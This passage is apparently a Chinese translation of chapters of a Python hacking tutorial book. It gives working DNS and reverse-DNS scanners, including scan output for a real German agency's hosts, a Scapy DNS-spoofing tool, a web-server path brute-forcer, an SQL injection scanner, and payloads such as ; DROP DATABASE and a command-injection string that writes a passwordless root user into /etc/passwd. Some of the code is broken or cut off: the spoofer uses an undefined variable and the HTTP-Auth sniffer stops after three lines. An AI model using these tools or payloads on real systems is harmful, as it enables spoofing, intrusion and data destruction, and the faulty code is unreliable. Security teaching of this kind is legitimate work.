
if len(sys.argv) < 3:
    print sys.argv[0] + ": <dict_file> <domain>"
    sys.exit(1)


def do_dns_lookup(name):
    try:
        print name + ": " + socket.gethostbyname(name)
    except socket.gaierror, e:
        print name + ": " + str(e)

try:
    fh = open(sys.argv[1], "r")

    for word in fh.readlines():
        do_dns_lookup(word.strip() + "." + sys.argv[2])

    fh.close()
except IOError:
    print "Cannot read dictionary " + file
```

这段源代码中唯一的新东西应该是 `socket.gethostbyname()` 函数，它简单地接受一个主机名并返回其IP地址。

### 6.6 反向DNS扫描器

反向方法能让你更快地找到目标，至少在IP地址存在PTR记录的情况下是这样。然而，如今这几乎总是成立的，因为像SMTP这样的服务依赖它来进行垃圾邮件过滤。
如果你通过使用WHOIS（第6.4节）发现了属于某个IP的网段，那么下一步你可以编写一个小脚本，以 `192.168.1.1-192.168.1.254` 的形式接收网段作为输入。`get_ips()` 函数将起始和结束IP地址拆分成字节，并将IP转换为十进制数。while循环将起始IP加一，并将其转换回4字节的IP地址，直到达到结束IP。也许你现在会问，为什么代码写得这么复杂？为什么不直接给最后一个数字加一呢？当然，你可以用那种方式实现算法，只要你不试图扫描大于C类的网络，一切都没问题。因为那样只有最后一个字节可用于主机，否则你需要一个能够计算B类和A类网络地址的算法。

```python
#!/usr/bin/python

import sys
import socket
from random import randint

if len(sys.argv) < 2:
    print sys.argv[0] + ": <start_ip>-<stop_ip>"
    sys.exit(1)


def get_ips(start_ip, stop_ip):
    ips = []
    tmp = []

    for i in start_ip.split('.'):
        tmp.append("%02X" % long(i))

    start_dec = long(''.join(tmp), 16)
    tmp = []

    for i in stop_ip.split('.'):
        tmp.append("%02X" % long(i))

    stop_dec = long(''.join(tmp), 16)

    while(start_dec < stop_dec + 1):
        bytes = []
        bytes.append(str(int(start_dec / 16777216)))
        rem = start_dec % 16777216
        bytes.append(str(int(rem / 65536)))
        rem = rem % 65536
        bytes.append(str(int(rem / 256)))
        rem = rem % 256
        bytes.append(str(rem))
        ips.append(".".join(bytes))
        start_dec += 1

    return ips

def dns_reverse_lookup(start_ip, stop_ip):
    ips = get_ips(start_ip, stop_ip)

    while len(ips) > 0:
        i = randint(0, len(ips) - 1)
        lookup_ip = str(ips[i])

        try:
            print lookup_ip + ": " + \
                str(socket.gethostbyaddr(lookup_ip)[0])
        except (socket.herror, socket.error):
            pass

        del ips[i]

start_ip, stop_ip = sys.argv[1].split('-')
dns_reverse_lookup(start_ip, stop_ip)
```

函数 `dns_reverse_lookup()` 完成了其余的工作。它随机遍历计算出的IP地址空间，并借助 `socket.gethostbyaddr()` 函数发送反向查询。`gethostbyaddr()` 的错误（如“未知主机”）会被 try-except 块忽略。

在德国联邦辐射防护局的IP地址上运行此脚本，你会得到以下结果：

```
./reverse-dns-scanner.py 194.94.68.0-194.94.69.255
194.94.69.75: ngainfo.bfs.de
194.94.69.82: extranet.bfs.de
194.94.69.121: www.bfs.de
194.94.69.77: sk.bfs.de
194.94.69.68: groupware.bfs.de
194.94.69.71: test.bfs.de
194.94.69.100: ox-groupware.bfs.de
194.94.69.70: assearchive.bfs.de
194.94.69.123: jp-files.bfs.de
194.94.69.114: ndkk.bfs.de
194.94.69.80: mx02.sz.bfs.de
194.94.69.72: isizurs.bfs.de
194.94.69.106: node1.extern.bfs.de
194.94.69.116: hrq.bfs.de
194.94.69.94: tecdovpn.sz.bfs.de
194.94.69.103: mx01.sz.bfs.de
194.94.69.117: hrqreg.bfs.de
194.94.69.122: node2.extern.bfs.de
194.94.69.118: elan.bfs.de
194.94.69.78: melodionline.bfs.de
194.94.69.74: odlinfo.bfs.de
194.94.69.69: intranet.bfs.de
194.94.69.102: fw01.sz.bfs.de
194.94.69.67: dns01.bfs.de
194.94.69.73: pvgb.bfs.de
194.94.69.107: elan.imis.bfs.de
194.94.69.104: rayvpn.bfs.de
194.94.68.1: testptr.bfs.de
194.94.69.81: burg.bfs.de
194.94.69.111: era.bfs.de
194.94.69.108: filetransfer.bfs.de
194.94.69.83: doris.bfs.de
```

如你所见，这样的扫描能快速提供关于网络的有趣信息。

### 6.7 DNS欺骗

DNS欺骗，与ARP欺骗（参见第4.2节）一样，是最流行的中间人攻击变体。与ARP欺骗类似，攻击者发送一个响应，将自己的IP地址作为对DNS查询的回答，希望他们的回答能在真实域名服务器的回答之前到达。

因此，我们使用备受喜爱的Scapy库。RST守护进程（参见第5.11节）的源代码非常相似。我们借助Scapy的sniff()函数嗅探网络流量，但这次我们只对来自或发往端口53的UDP数据包感兴趣。DNS可以与TCP一起使用，但为了保持代码尽可能简单，我们跳过了这些不常见的数据包。此外，该工具需要一个主机文件来知道应该为哪个主机欺骗哪个IP地址。

```
217.79.220.184 *
80.237.132.86 www.datenliebhaber.de
192.168.23.42 www.ccc.de
```

主机文件的格式与Linux或Unix系统中已知的 `/etc/hosts` 文件相同。第一个条目是IP地址，第二个是主机名，用空格分隔。星号作为主机名意味着我们应该为所有主机名欺骗这个IP地址。

```python
#!/usr/bin/python

import sys
import getopt
import scapy.all as scapy

dev = "eth0"
filter = "udp port 53"
file = None
dns_map = {}
```

def handle_packet(packet):
    ip = packet.getlayer(scapy.IP)
    udp = packet.getlayer(scapy.UDP)
    dhcp = packet.getlayer(scapy.DHCP)

    # 标准（A记录）DNS查询
    if dns.qr == 0 and dns.opcode == 0:
        queried_host = dns.qd.qname[:-1]
        resolved_ip = None

        if dns_map.get(queried_host):
            resolved_ip = dns_map.get(queried_host)
        elif dns_map.get('*'):
            resolved_ip = dns_map.get('*')

        if resolved_ip:
            dns_answer = scapy.DNSRR(rrname=queried_host + ".",
                                    ttl=330,
                                    type="A",
                                    rclass="IN",
                                    rdata=resolved_ip)

            dns_reply = scapy.IP(src=ip.dst, dst=ip.src) / \
                        scapy.UDP(sport=udp.dport,
                                  dport=udp.sport) / \
                        scapy.DNS(
                            id = dns.id,
                            qr = 1,
                            aa = 0,
                            rcode = 0,
                            qd = dns.qd,
                            an = dns_answer
                        )

            print "Send %s has %s to %s" % (queried_host,
                                            resolved_ip,
                                            ip.src)
            scapy.send(dns_reply, iface=dev)


def usage():
    print sys.argv[0] + " -f <hosts-file> -i <dev>"
    sys.exit(1)


def parse_host_file(file):
    for line in open(file):
        line = line.rstrip('\n')

        if line:
            (ip, host) = line.split()
            dns_map[host] = ip

try:
    cmd_opts = "f:i:"
    opts, args = getopt.getopt(sys.argv[1:], cmd_opts)
except getopt.GetoptError:
    usage()

for opt in opts:
    if opt[0] == "-i":
        dev = opt[1]
    elif opt[0] == "-f":
        file = opt[1]
    else:
        usage()

if file:
    parse_host_file(file)
else:
    usage()

print "Spoofing DNS requests on %s" % (dev)
scapy.sniff(iface=dev, filter=filter, prn=handle_packet)

函数 `handle_packet` 会在每个嗅探到的数据包被调用。它首先解码IP、UDP和DNS层以访问单个协议属性，并确保我们确实捕获了一个DNS查询数据包。如果数据包实际上是一个DNS查询，头部属性 `qr` 被设置为零；如果是一个响应数据包，则设置为一。相比之下，选项 `opcode` 定义了数据包的子类型。零代表一个“标准”A记录请求，因此将主机名解析为IP地址。PTR请求则将名称解析为IP地址（更多子类型请参见表6.1）。AA位定义此数据包是否包含权威答案，即被查询的服务器本身是否负责所请求的域名，或者它只是转发了请求。`rcode` 选项负责错误处理。值为零表示解析没有失败。

在每个DNS响应中，查询信息都包含在答案旁边。答案仅由请求的主机、从我们的主机文件中读取的伪造IP地址以及表示正向解析的A类型组成，同时包含表示互联网地址的IN类别。源和目标IP及端口被交换，因为这个数据包是对我们捕获的数据包的响应。最后但同样重要的是，该数据包当然会被发送回去。

这种攻击非常容易检测，因为可以看到一个请求对应两个响应数据包。此外，DNS的变体已经发展到对其回复进行加密签名，以便客户端可以判断它是否是合法的答案。最常用的变体是DNSSEC。

### 6.8 工具

#### 6.8.1 Chaosmap

Chaosmap是一个DNS / Whois / Web服务器扫描器和信息收集工具。它实现了一个DNS映射器，可以选择性地发送WHOIS请求，从而查找域名或IP的所有者。这也适用于反向查找。此外，它还适用于使用字典扫描Web服务器，以查找隐藏的设备和文件，例如密码和备份文件。如果需要，可以在请求实际的Web服务器之前，先在Google上搜索这些文件和目录。最后但同样重要的是，它可以用于收集给定域名的电子邮件地址，或扫描域名以查找所谓的Google黑客请求。

## HTTP 黑客

**摘要** 超文本传输协议，简称HTTP，可能是互联网上最广为人知的协议。如今它如此主导，以至于许多人甚至认为HTTP（或万维网）就是互联网。

不仅有信息网站、购物门户、搜索引擎、电子邮件和论坛服务，还有办公软件、维基、博客、日历、社交网络、聊天软件、电子政务应用等等。这个列表可以无限延伸。Google甚至构建了一个完全由Web应用程序和存储在云端的数据组成的操作系统（这取决于你是否喜欢它）。

如今大多数攻击都针对Web应用程序，而Web浏览器是首选的攻击工具，这并不奇怪。有足够的理由深入研究Web的安全性。

### 7.1 协议概述

HTTP是一个无状态的明文协议。这意味着每个请求都作为简单文本发送，并且独立于之前的请求。因此，自己扮演“Web浏览器”相当容易。使用经典的 `telnet` 程序或著名的 `netcat` 工具连接到某个Web服务器的80端口，并发送以下请求：

```
telnet www.datenterrorist.de 80
GET / HTTP/1.0
```

你完成了。这就是一个有效的HTTP 1.0请求所需的全部内容。通过按回车键用空行关闭输入，服务器将向你发送响应，就像你用普通浏览器触发请求一样。让我们详细看看这里发生了什么。

GET是所谓的HTTP方法，如表7.1所示，还有更多可用方法。**GET** 应用于请求资源，**POST** 则用于发送数据，POST请求保证只发送一次，或者会询问用户是否要重新发送。此外，HTTP 1.0定义了一个 **HEAD** 方法，它实现了一个GET方法但不期望内容主体，即HTML页面、图像或其他任何内容，服务器只返回HTTP头。HTTP 1.1定义了另外五个方法：**PUT** 用于创建新资源或更新现有资源，**DELETE** 用于删除资源，**OPTIONS** 用于请求可用的方法和其他属性，如可用的内容编码，**TRACE** 用于调试目的，**CONNECT** 用于使Web服务器连接到另一个Web服务器或代理。

表7.1 HTTP方法

| 方法 | 描述 |
|---|---|
| GET | 请求资源 |
| POST | 发送数据以在服务器上存储或更新 |
| HEAD | 仅接收请求的头部 |
| PUT | 创建或更新资源 |
| DELETE | 删除资源 |
| OPTIONS | 列出Web服务器支持的所有方法、内容类型和编码 |
| TRACE | 将输入作为输出发送回去 |
| CONNECT | 将此服务器/代理连接到另一个HTTP服务器/代理 |

`TRACE` 方法应该始终在你的Web服务器上禁用，因为攻击者可以滥用它来实施所谓的跨站脚本攻击（见第7.11节）。

此外，HTTP 1.1请求需要有一个主机头。

```
telnet www.codekid.net 80
GET / HTTP/1.1
Host: www.codekid.net
```

所有其他可以使用的头部选项（见图7.1）都是可选的。通过发送 `Connection` 选项，我们可以告诉Web服务器我们将发送其他请求，它们不应该在此请求后关闭连接。**Content-Length** 定义了内容主体的长度（以字节为单位），**Content-Type** 定义了MIME类型。其他重要的请求选项包括 **Referer**，它包含生成此请求的URL，

## 7.1 HTTP 响应头

| 版本 | 状态码 | 状态消息 |
| :--- | :--- | :--- |
| Server | | |
| Content-Type | | |
| Content-Length | | |
| Content-Encoding | | |
| Transfer-Encoding | | |
| Connection | | |
| Cache-Control | | |
| ETag | | |
| Expires | | |
| Location | | |
| Pragma | | |
| Set-Cookie | | |
| WWW-Authenticate | | |
| Via | | |
| Age | | |
| Date | | |
| Extensions | | |

图 7.2 HTTP 响应头

**Authorization**，用于 HTTP-Auth 实现登录功能，以及 **Cookie**，它包含所有 cookie。

**Cookie** 是名称/值对，服务器要求客户端保存并在每次请求时重新发送。你可以在第 7.6 节关于 cookie 操作的内容中阅读更多关于 cookie 的信息。

基本模式的 HTTP 认证仅使用 Base64 对用户名/密码组合进行编码，但不加密。为了真正的安全，应该使用摘要访问认证！否则，攻击者可以像第 7.7 节演示的那样直接获取它们。

图 7.2 显示了一个典型的 HTTP 响应。除了 HTTP 版本之外，唯一固定的部分是状态码和状态消息。

**HTTP 状态码**可以分为五个不同的组。如果以 1 开头，服务器要求下一个请求有所不同（例如，使用更新的 HTTP 版本）。如果以 2 开头，请求成功且没有任何错误。3 表示成功但被重定向的请求。4 表示失败。最常见的是 404，表示找不到请求的资源，以及 403，表示访问尝试未被授权。如果你在开头得到 5，你的请求产生了严重的错误，例如 500 内部服务器错误消息。最重要的状态码及其描述列表可以在表 7.2 中找到。

除了 content-length、content-type 和 content-encoding 之外，另一个重要的 HTTP 响应头是 **Location**，它包含请求的 URL，以及 **Set-Cookie**，用于在客户端设置一个 cookie。

**表 7.2 最重要的 HTTP 状态码**

| 状态码 | 描述 |
| :--- | :--- |
| 200 | 请求成功 |
| 201 | 资源被新创建 |
| 301 | 资源永久移动 |
| 307 | 资源临时移动 |
| 400 | 无效请求 |
| 401 | 需要授权 |
| 403 | 访问被拒绝 |
| 404 | 找不到资源 |
| 405 | 方法不允许 |
| 500 | 内部服务器错误 |

完整的 HTTP 协议描述，包括所有状态码，可以在 RFC 2616 中找到，地址为 [www.w3.org/Protocols/rfc2616/rfc2616.html](http://www.w3.org/Protocols/rfc2616/rfc2616.html)。

### 7.2 Web 服务

近年来，Web 服务已成为一大趋势。Web 服务是一种允许机器对机器通信的服务。为此目的开发了一些新的标准和协议，例如 REST，它使用 HTTP 方法 GET、PUT 和 DELETE 来实现 CRUD（创建、读取、更新、删除）API；XML-RPC，它允许通过 HTTP 进行 XML 编码的远程过程调用；以及 SOAP，它使得通过网络传输整个对象成为可能。SOAP 定义了另一种称为 WSDL（Web 服务描述语言）的 XML 格式，它描述了一个 Web 服务以及远程计算机如何自动生成存根代码来与之通信。

本书无法深入探讨特定 Web 服务协议的细节，因为本章仅应涵盖基于 HTTP 的攻击，但感兴趣的读者可以采用所描述的方法来攻击 Web 服务。通常，根本不需要攻击 Web 服务，因为它们的服务完全没有受到保护。如果需要攻击，像所谓的简单对象访问协议 SOAP 这样完整而复杂的协议应该能提供足够的可能性。

### 7.3 所需模块

本章中的大多数示例不使用 Python 发行版中集成的 urllib2 模块，而是使用 httplib2 模块，因为它提供了诸如缓存、重定向和压缩等额外的良好功能。

此外，我们将应用 BeautifulSoup 来解析 HTML 代码，以及 mitmproxy 来实现 HTTP 中间人攻击。
所有模块都可以通过执行以下命令快速安装：

```
pip install httplib2
pip install BeautifulSoup
pip install mitmproxy
```

现在让我们来破解一些源代码！

### 7.4 HTTP 头信息转储器

让我们从一个简单的热身开始，将 Web 服务器接收到的所有 HTTP 头选项转储到屏幕上。

```
1  #!/usr/bin/python
2  
3  import sys
4  import httplib2
5  
6  if len(sys.argv) < 2:
7      print sys.argv[0] + ": <url>"
8      sys.exit(1)
9  
10 webclient = httplib2.Http()
11 header, content = webclient.request(sys.argv[1], "GET")
12 
13 for field, value in header.items():
14     print field + ": " + value
```

你可以选择性地向构造函数 `Http()` 提交一个目录以激活缓存。实际工作由函数 `request()` 完成，它接受 HTTP 方法和 URL 参数。它返回两个值：一个包含头数据的字典（我们稍后将输出它），以及 URL 的内容（例如 HTML 页面），我们在第一个示例中将忽略它。

### 7.5 Referer 欺骗

HTTP 中一个有趣的头信息是 referer，浏览器在每个请求中都会发送它。它包含此请求来源的 URL。一些 Web 应用程序将其用作安全功能，以确定请求是否来自内部网络，并因此得出用户必须已登录的结论。

这是一个非常糟糕的想法，因为 referer 头可以被自由操纵，正如接下来的示例所示。

```
1 #!/usr/bin/python
2 
3 import sys
4 import httplib2
5 
6 if len(sys.argv) < 2:
7     print sys.argv[0] + ": <url>"
8     sys.exit(1)
9 
10 headers = {'Referer': 'http://www.peter-lustig.com'}
11 webclient = httplib2.Http()
12 response, content = webclient.request(sys.argv[1],
13                                       'GET',
14                                       headers=headers)
15 print content
```

我们将要发送的头数据写入一个字典，request 方法将其作为参数接受。因此，字典的键是否是有效的 HTTP 头或完全是垃圾并不重要。

### 7.6 Cookie 的操作

HTTP 是一种无状态协议。如前所述，客户端发送的每个请求都完全独立于其他请求。它们不知道其他请求的任何信息。通过使用一些技巧，Web 开发人员能够通过将希望是唯一的且难以猜测的数字固定到访问者身上来规避 HTTP 的无状态属性，即所谓的会话 ID。这会随每个请求一起发送以标识客户端，并且顾名思义，它应该对一个会话有效，并在注销过程后被删除。有几个已知案例，其中这样的数字被保存到 cookie 中。完整的 cookie 数据会随属于生成该 cookie 的域或主机的每个请求一起发送。有时，如今更常见的是，cookie 通过在各种网站（如 Google Ads）上显示的广告中实现来跟踪用户，以分析用户的消费行为。这就是为什么 cookie 声誉不佳，但它们可以并且被用于许多其他方式。例如，在框架中通过包含会话 ID、登录标志甚至明文用户名和密码来处理身份验证。

无论你的 cookie 中保存了什么，以及 Web 开发人员如何努力保护其应用程序免受敏锐攻击（如 SQL 甚至命令注入，稍后会详细介绍），cookie 经常被忽视。这是因为它们似乎在后台无形地运行。人们不期望它们像 HTTP 头那样被操纵，这使得它们更具吸引力。所以让我们写一个 cookie 操纵器！

```
1 #!/usr/bin/python
2 
3 import sys
4 import httplib2
5 
6 if len(sys.argv) < 3:
7     print sys.argv[0] + ": <url> <key> <value>"
8     sys.exit(1)
9 
10 webclient = httplib2.Http()
11 headers = {'Cookie': sys.argv[2] + '=' + sys.argv[3]}
12 response, content = webclient.request(sys.argv[1],
13                                      'GET',
14                                      headers=headers)
15 print content
```

Cookie 通过 Cookie 头发送，由分号分隔的键/值对组成。服务器使用 Set-Cookie 头要求客户端保存一个 cookie。

每个 cookie 都有一个生命周期。有些仅对当前会话有效，有些则持续到特定的时间单位，如 1 天。如果你在读取 cookie 数据时遇到魔法词 *secure*，这意味着该 cookie 应仅通过 HTTPS 连接发送。这并不能使其在防止 cookie 操作方面更加安全。在本章末尾的工具部分，你可以找到一个用于窃取标准 HTTPS cookie 的程序。

完全禁用 cookie 可能会导致某些网站无法使用，因此最好安装一个浏览器插件，可以有选择地允许 cookie。Firefox 的一个解决方案是 Cookie Monster。你可以在以下 URL 找到它：http://www.ampsoft.net/utilities/CookieMonster.php。

### 7.7 HTTP-Auth 嗅探

大多数 HTTP 认证都在所谓的基本模式下运行。许多管理员甚至不知道，当选择此方法时，登录数据是以明文传输的，因为它在通过网络发送之前仅使用 Base64 进行编码。一个简短的脚本应该演示攻击者获取所有此类 HTTP 认证是多么容易。

```
1 #!/usr/bin/python
2 
3 import re
```

### 7.8 Web服务器扫描

在作者迄今为止见过的几乎所有Web服务器上，都存在至少一个不应向全世界公开、却因服务器配置问题而被公开的文件或目录。人们普遍误以为这样的文件或目录无法被发现，因为它们没有在任何网页上被链接。

只需几行Python代码，再配合一个包含每行可能存在的、不可见但有趣的文件和目录名称的字典，我们就能证明这个假设是错误的。IT安全的基本原则之一就是“隐晦式安全”行不通。

首先，创建如下所示的字典文件。更好的字典可以在工具Chaosmap（参见第7.15节）的捆绑包中找到。

```
old
admin
doc
documentation
backup
transfer
lib
include
sql
conf
```

字典文件将在for循环中逐条遍历。首先，我们在搜索条目后附加一个斜杠，然后是两个斜杠，因为某些Web服务器的配置错误会导致其身份验证机制仅对单个斜杠做出反应。这类问题最著名的例子可能是集成在Axis监控摄像头中的服务器（参见 http://packetstormsecurity.org/files/31168/core.axis.txt）。

最后但同样重要的是，我们尝试将搜索词与目录遍历结合使用。目录遍历试图通过在搜索条目前添加“../”来进入父目录。经过篡改的词会被附加到基础URL后面，然后发送给Web服务器。

如果脚本以文件模式运行，我们会在每个搜索条目后附加一系列可能的其他后缀，例如波浪号（~）、.old 和 .back，以查找备份文件。

```python
#!/usr/bin/python

import sys
import getopt
import httplib2

# Try to get url from server
def surf(url, query):
    print "GET " + query

    try:
        response, content = web_client.request(url)

        if response.status == 200:
            print "FOUND " + query
    except httplib2.ServerNotFoundError:
        print "Got error for " + url + \
              ": Server not found"
        sys.exit(1)

# Dictionary file
query_file = "web-queries.txt"

# Target http server and port
host = "localhost"
port = 80

# Run in file mode?
file_mode = False

# Parsing parameter
try:
    cmd_opts = "f:Fh:p:"
    opts, args = getopt.getopt(sys.argv[1:], cmd_opts)
except getopt.GetoptError:
    print sys.argv[0] + """
    -f <query_file>
    -F(ile_mode)
    -h <host>
    -p <port>"""
    sys.exit(0)

for opt in opts:
    if opt[0] == "-f":
        query_file = opt[1]
    elif opt[0] == "-F":
        file_mode = True
    elif opt[0] == "-h":
        host = opt[1]
    elif opt[0] == "-p":
        port = opt[1]

if port == 443:
    url = "https://" + host
elif port != 80:
    url = "http://" + host + ":" + port
else:
    url = "http://" + host

# This pattern will be added to each query
salts = ('~', '~1', '.back', '.bak',
         '.old', '.orig', '_backup')

# Get a web browser object
web_client = httplib2.Http()

# Read dictionary and handle each query
for query in open(query_file):
    query = query.strip("\n")

    # Try dictionary traversal
    for dir_sep in ['/', '//', '/test/../']:
        url += dir_sep + query

        if file_mode:
            for salt in salts:
                url += salt
                surf(url,
                    dir_sep + query + salt)
        else:
            surf(url, dir_sep + query)
```

### 7.9 SQL注入

直到最近，本书作者还认为SQL注入漏洞只存在于由不知名公司开发的简陋网页中，因为这种弱点非常容易理解和避免（至少在大多数情况下是这样），但他被上了一课！

来自Anonymous和Lulz Sec等组织的攻击清楚地表明，SQL注入仍然是一个热门话题。对索尼多个网站、政府机构、PlayStation网络等的入侵，都不仅仅是通过SQL注入就成功了！

因此，是时候编写一个扫描器，定期搜索你自己的网站以查找这些攻击向量了。为避免误解，这个自动扫描器的目的并非找出所有漏洞。对于这样一个简单的脚本来说，这根本不可能，但它应该能显示出最明显的漏洞，并让你意识到这个问题。

SQL注入攻击到底是如何工作的？为了阐明这一点，我们首先必须了解现代Web应用程序的典型构造。如今，几乎所有网页都是动态的，这意味着它们不会总是为相同的请求提供相同的HTML页面，而是根据用户输入和属性做出反应，并生成与之相关的内容。这些输入要么通过URL以 `http://some.host.net/index.html?param=value` 的形式发送（GET请求），要么借助表单（大多数时候使用POST方法传输数据，因此对普通用户不可见）发送。所有动态元素都可以归结为GET和POST请求，无论它们是通过直接用户交互、AJAX函数、SOAP、REST、Flash、Java还是其他任何插件调用触发的。为了真正完整，我们必须将列表扩展到cookies、PUT以及其他HTTP头，如Language或Referer。大多数动态Web应用程序借助SQL数据库来实现其动态性。也存在例外情况，例如服务器端包含、执行shell命令的脚本（命令注入是下一节的主题），或者更特殊的如NoSQL或XML数据库，甚至更奇特的以至于这里根本没有列出。

Web服务器通过GET或POST接收到用户输入后，会触发其上的CGI或PHP、ASP、Python、Ruby或其他程序，该程序使用这些数据向SQL数据库发起查询。例如，在登录尝试中，这可能会生成以下SQL代码：

```sql
SELECT COUNT(*) FROM auth WHERE username="hans" AND password="wurst"
```

假设用户名和密码未经任何过滤就直接插入到SQL命令中，那么恶意攻击者就可以注入奇怪的身份验证数据。作为用户名，他可以发送 ` OR ""=""`，作为密码也发送 ` OR ""=""`。数据库现在接收到以下命令：

```sql
SELECT COUNT(*) FROM auth WHERE username="" OR ""="" AND password="" OR ""=""
```

空等于空永远为真，这导致整个语句总是返回真。如果调用代码仅检查结果是真还是大于零，那么攻击者甚至无需知道任何用户名或密码就成功登录了！这就是SQL注入著名的“芝麻开门”把戏！

错误地，一些开发者认为SQL注入只可能发生在基于字符串的输入上。这种误解在例如PHP开发者中很常见，他们认为只需激活Magic-Quotes设置就安全了。Magic-Quotes负责用反斜杠转义像 ' 和 " 这样的字符，以防止它们被子系统解释为特殊字符。在最好的情况下，这种自动函数甚至会转义反斜杠本身，否则攻击者可以简单地转义引号使其失效，例如输入 ` OR ""="`，转义后得到 ` OR ""="`。这是一种可以用来绕过各种安全机制的技巧。检查你的代码，不要盲目相信魔法般的安全机制！

但是，当用于注入的参数不是字符串而是整数时会发生什么？这里一些转义函数根本不起作用。在最坏的情况下，你处理的是一种无类型编程语言，它甚至不使用对象关系映射器，因此不保证类型安全。那么攻击者就可以在ID参数后附加 `; DROP DATABASE`，毁掉你整个周末！对攻击者来说没有限制，因为他可以自由添加任何SQL代码，并且根据网页的构造，他甚至可以立即看到结果。那么他不仅可以转储整个数据库，还可以操纵数据、插入新用户账户、删除任何东西等等。他不仅可以使用冒号来附加额外的SQL命令，还可以使用UNION关键字来扩展select语句。

开发者应该始终不信任用户，并为他或她使用的每个子系统消除或转义所有特殊字符。他们还应该避免在错误消息中过于具体，永远不要提供详细的SQL错误或堆栈跟踪。

注入SQL代码的其他可能性包括使用`--`或`/*`注释掉后续代码，甚至利用数据库内部函数（如`char(0x27)`，其中0x27是单引号的十六进制值）动态生成代码的复杂攻击。

如果这还不够，现代数据库系统如今提供的功能远不止于结构化数据的保存、更新、删除和查询。它们还支持编程触发器和存储过程，甚至能实现执行shell命令（MySQL中通过`system`，MS-SQL中通过`xp_cmdshell`）或操纵Windows注册表等奇特功能。能够注入SQL代码的攻击者可以利用数据库的所有功能，如果数据库以root或Admin账户运行，甚至可能获得root shell！这样一来，一个开发者可能以“谁在乎？数据都是公开的”为由轻易忽略的简单SQL注入，就可能导致整个系统被攻陷。

这足以成为深入探究的理由。如果想了解更多关于SQL注入攻击的知识，作者建议阅读Burp-Proxies的作者Dafydd Stuttard和Marcus Pinto所著的《黑客攻防技术宝典：Web实战篇》。

让我们编写一个Python程序，至少找出最大的漏洞。

```python
#!/usr/bin/python

###[ 加载模块

import sys
import httplib2
from urlparse import urlparse
from BeautifulSoup import BeautifulSoup

###[ 全局变量

max_urls = 999
inject_chars = ["'",
                "--",
                "/*",
                "'"]
error_msgs = [
    "syntax error",
    "sql error",
    "failure",
]

known_url = {}
already_attacked = {}
attack_urls = []
```

#### 子程序

```python
def get_abs_url(link):
    """
    检查链接是否为相对路径，并添加协议和主机名。
    过滤掉mailto等不需要的链接以及不指向我们基础主机的链接。
    """
    if link:
        if "://" not in link:
            if link[0] != "/":
                link = "/" + link

            link = protocol + "://" + base_host + link

        if "mailto:" in link or base_host not in link:
            return None
        else:
            return link

def spider(url):
    """
    检查我们是否不知道这个URL。
    爬取该URL。
    提取新链接。
    递归爬取所有新链接。
    """
    if len(known_url) >= max_urls:
        return None

    if url:
        (n_proto, n_host, n_path,
         n_params, n_query, n_frag) = urlparse(url)

        if not known_url.get(url) and n_host == base_host:
            try:
                sys.stdout.write(".")
                sys.stdout.flush()

                known_url[url] = True
                response, content = browser.request(url)

                if response.status == 200:
                    if "?" in url:
                        attack_urls.append(url)

                soup = BeautifulSoup(content)

                for tag in soup('a'):
                    spider(get_abs_url(tag.get('href')))
            except httplib2.ServerNotFoundError:
                print "Got error for " + url + \
                    ": Server not found"
            except htttplib2.RedirectLimit:
                pass

def found_error(content):
    """
    尝试在HTML中查找错误消息。
    """
    got_error = False

    for msg in error_msgs:
        if msg in content.lower():
            got_error = True

    return got_error

def attack(url):
    """
    解析URL的参数。
    注入特殊字符。
    尝试猜测攻击是否成功。
    """
    (a_proto, a_host, a_path,
     a_params, a_query, a_frag) = urlparse(url)

    if not a_query in already_attacked.get(a_path, []):
        already_attacked.setdefault(a_path, []).append(a_query)

        try:
            sys.stdout.write("\nAttack " + url)
            sys.stdout.flush()
            response, content = browser.request(url)

            for param_value in a_query.split("&"):
                param, value = param_value.split("=")

                for inject in inject_chars:
                    a_url = a_proto + "://" + \
                            a_host + a_path + \
                            "?" + param + "=" + inject
                    sys.stdout.write(".")
                    sys.stdout.flush()
                    a_res, a_content = browser.request(a_url)

                    if content != a_content:
                        print "\nGot different content " + \
                              "for " + a_url
                        print "Checking for exception output"
                        if found_error(a_content):
                            print "Attack was successful!"
        except (httplib2.ServerNotFoundError,
                httplib2.RedirectLimit):
            pass

###[ 主程序部分

if len(sys.argv) < 2:
    print sys.argv[0] + ": <url>"
    sys.exit(1)

start_url = sys.argv[1]
(protocol, base_host,
 path, params, query, frag) = urlparse(start_url)
browser = httplib2.Http()

sys.stdout.write("Spidering")
spider(start_url)
sys.stdout.write(" Done.\n")

for url in attack_urls:
    attack(url)
```

该工具的核心是一个网络蜘蛛或爬虫，即一个从Web服务器读取HTML页面、使用BeautifulSoup模块解析并提取所有链接的程序代码。此任务在`spider()`函数中实现。首先，它检查该URL是否已被调用过。如果没有，则获取HTML代码并提取所有链接。如果链接包含问号，因此接收额外参数，则将其添加到`attack_urls`列表中。此脚本的蜘蛛算法仅是基础性的。它旨在解释原理，而非通过复杂性困扰读者。它只提取a标签的链接，忽略了大量内容。如今，网络爬取是一项繁琐的任务。想想AJAX调用、Javascript代码、Flash类、ActiveX对象、Java小程序等中的链接。可以根据需要通过更新`spider()`函数中的解析器代码来扩展该脚本。

由`spider()`函数填充的可能可攻击链接列表被逐个迭代，并对每个链接应用`attack()`函数。它将URL解析为其组成部分，如协议、主机、路径和查询字符串。路径包括被调用的网页或Web应用程序的路径，查询字符串包含所有参数。通过路径和查询字符串的组合，`attack()`函数检查此URL是否已被攻击过。如果没有，它会在`already_attacked`字典中记住它。现在，我们向每个参数添加常见的SQL注入字符，并将修改后的URL发送到服务器。根据其反应，脚本尝试猜测攻击是否成功。为此，它调用正常的URL并将其结果与修改后URL的结果进行比较。如果不相同，则扫描HTML源代码以查找错误消息的常见模式。

### 7.10 命令注入

命令注入攻击与SQL注入攻击非常相似。如果Web服务器上的程序接受未经过滤或过滤不当的输入，并将其作为shell命令执行，则可能发生命令注入攻击。

这种攻击在1990年代末/2000年初非常著名，但由于框架和编程语言API扩展的广泛使用，近年来已迅速减少。不久前，通过执行`os.system("echo '" + msg + "' mail user")`来发送邮件要容易得多，但如今人们使用`smtplib`等库。

命令注入的问题与SQL注入完全相同：用户被允许插入对子系统（在这种情况下是shell）具有特殊含义的字符。这里应提到以下字符：用于连接命令的`;`、`|`、`&&`和`||`，用于重定向程序输出的`<`和`>`，以及用于注释掉代码的`#`。

在上面的例子中，一封包含`hacker::0:0:root:/root:/bin/zsh' > /etc/passwd #`的电子邮件消息，如果Web服务器或被调用的脚本以root身份运行，那么执行的shell命令将是：

```
echo 'hacker::0:0:root:/root:/bin/zsh' > /etc/passwd #' |mail user
```

这将添加一个名为hacker且无密码的新root用户。

